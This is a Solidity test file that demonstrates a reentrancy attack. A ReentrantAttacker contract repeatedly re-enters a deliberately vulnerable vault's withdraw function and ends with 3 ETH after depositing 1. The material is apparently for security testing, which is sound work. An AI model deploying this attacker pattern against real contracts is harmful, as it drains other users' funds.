// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import { EtherShieldTest } from "./helpers/EtherShieldTest.sol";
import { VulnerableVault } from "../src/vulnerable/VulnerableVault.sol";

contract ReentrantAttacker {
    VulnerableVault private immutable vault;

    uint256 private reentries;
    uint256 private constant MAX_REENTRIES = 2;

    constructor(VulnerableVault vault_) {
        vault = vault_;
    }

    function attack() external payable {
        vault.deposit{ value: msg.value }();
        vault.withdraw();
    }

    receive() external payable {
        if (reentries < MAX_REENTRIES && address(vault).balance >= 1 ether) {
            reentries++;
            vault.withdraw();
        }
    }
}

contract ReentrancyTest is EtherShieldTest {
    VulnerableVault private vault;

    function setUp() public override {
        super.setUp();
        vault = new VulnerableVault();
    }

    function test_ReentrancyWithdrawsMoreThanAttackerDeposit() public {
        // The victim provides liquidity to the vault.
        vm.prank(alice);
        vault.deposit{ value: 5 ether }();

        // The test contract funds the attacker with 1 ETH.
        vm.deal(address(this), 10 ether);

        ReentrantAttacker malicious = new ReentrantAttacker(vault);
        uint256 attackerDeposit = 1 ether;

        malicious.attack{ value: attackerDeposit }();

        // The attacker receives 3 ETH after depositing only 1 ETH.
        assertEq(address(malicious).balance, 3 ether);
        assertGt(address(malicious).balance, attackerDeposit);

        // The attacker's recorded balance is cleared after the calls return.
        assertEq(vault.balances(address(malicious)), 0);

        // The vault started with 6 ETH and paid out 3 ETH.
        assertEq(address(vault).balance, 3 ether);
    }
}
